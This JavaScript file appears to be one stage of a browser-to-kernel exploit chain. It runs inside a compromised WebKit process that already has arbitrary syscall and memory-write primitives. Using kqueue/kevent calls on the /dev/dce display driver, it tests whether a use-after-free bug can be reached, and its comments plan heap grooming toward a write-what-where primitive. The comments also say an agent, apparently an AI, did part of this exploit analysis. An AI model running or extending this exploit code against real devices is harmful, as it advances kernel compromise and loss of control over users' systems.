// F7 REACHABILITY CHECK (benign, decisive): every F7 reclaim attempt fires on the softc's PRISTINE original
// knlist (never forged, never garbage, never a crash) across all spray strategies. Agent proved the knote
// holds NO softc ref; [O+0x28] is the per-pid /dev/dce fd-OPEN count and the ctor DEDUPES by pid. So if the
// WebKit/browser process ALREADY holds /dev/dce open (DCE = Display Control Engine, used for rendering), our
// open bumps the shared softc to refcount 2, the child's close drops it to 1, and O is NEVER freed => no UAF,
// forever-benign fires. This probe tests that WITHOUT any close/race/forge: do an EV_ADD with the dce-event
// filter (-13, selector 6) on a fresh kqueue WITHOUT opening /dev/dce ourselves first.
//   noopen_EV_ADD == 0  => a dce softc ALREADY EXISTS for our pid (browser holds /dev/dce open) => refcount
//     can't reach 0 from our close => F7 UAF is UNREACHABLE in the WebKit process (reachability wall).
//   noopen_EV_ADD == -1 (and withopen == 0) => no pre-existing dce fd; our open is the only holder, O frees
//     on close => the reclaim failure is elsewhere, keep attacking reclaim.
// Pure benign: one kqueue, two EV_ADDs on a LIVE softc, one open. No close, no forged content. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_OPEN = 0x5, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, SEL = 6;

let st = null;

function poc_run() {
  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const mk = (key) => { const k = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(k + i, 0n); write64(k + 0x00, (BigInt(SEL) << 48n) | BigInt(key)); write16(k + 0x08, DCE_FILTER); write16(k + 0x0a, EV_ADD); return k; };
  const kNoOpen = mk(1), kWithOpen = mk(2);

  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };

  // kqueue, then EV_ADD WITHOUT opening /dev/dce ourselves (does a softc already exist for our pid?)
  const kq = poc_syscall(SYS_KQUEUE, []);
  const addNo = poc_syscall(SYS_KEVENT, [0, kNoOpen, 1, 0, 0, 0]);
  // now open /dev/dce ourselves, then EV_ADD again (sanity: attach works once we definitely hold a fd)
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  const addYes = poc_syscall(SYS_KEVENT, [0, kWithOpen, 1, 0, 0, 0]);
  kq.forward = [{ to: addNo, arg: 0 }, { to: addYes, arg: 0 }];

  const s_kq = re(kq); const s_addNo = re(addNo); const s_op = re(op); const s_addYes = re(addYes);
  st = { kq: s_kq, addNo: s_addNo, op: s_op, addYes: s_addYes };
  return seq;
}

function poc_main() {
  if (!st) { beacon('F7REF', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const addNo = slot(st.addNo), op = slot(st.op), addYes = slot(st.addYes);
  beacon('F7REF', `kq=${slot(st.kq)} noopen_EV_ADD=${addNo} open=${op} withopen_EV_ADD=${addYes}`);
  flush_beacons();
  let v;
  if (addNo === 0) v = `REACHABILITY WALL: EV_ADD succeeded WITHOUT us opening /dev/dce => a dce softc ALREADY EXISTS for our pid (browser holds /dev/dce open for rendering). Per-pid dedup + fd-refcount means our close can NEVER drive [O+0x28] to 0 => O is never freed => F7 UAF is UNREACHABLE from the WebKit process. F7 caps at DoS + constant/zero write; controlled WWW via this reclaim is dead in this context.`;
  else if (addYes === 0) v = `no pre-existing dce softc (noopen EV_ADD=${addNo} failed; withopen=${addYes} ok). Our open is the only holder, so close SHOULD free O. The reclaim failure is elsewhere (UMA bucket feng-shui) — keep attacking reclaim.`;
  else v = `inconclusive: noopen=${addNo}, withopen=${addYes}. If withopen also failed, the attach precond (selector/open) regressed this run; re-check.`;
  beacon('F7REF', `VERDICT ${v}`);
  flush_beacons();
}
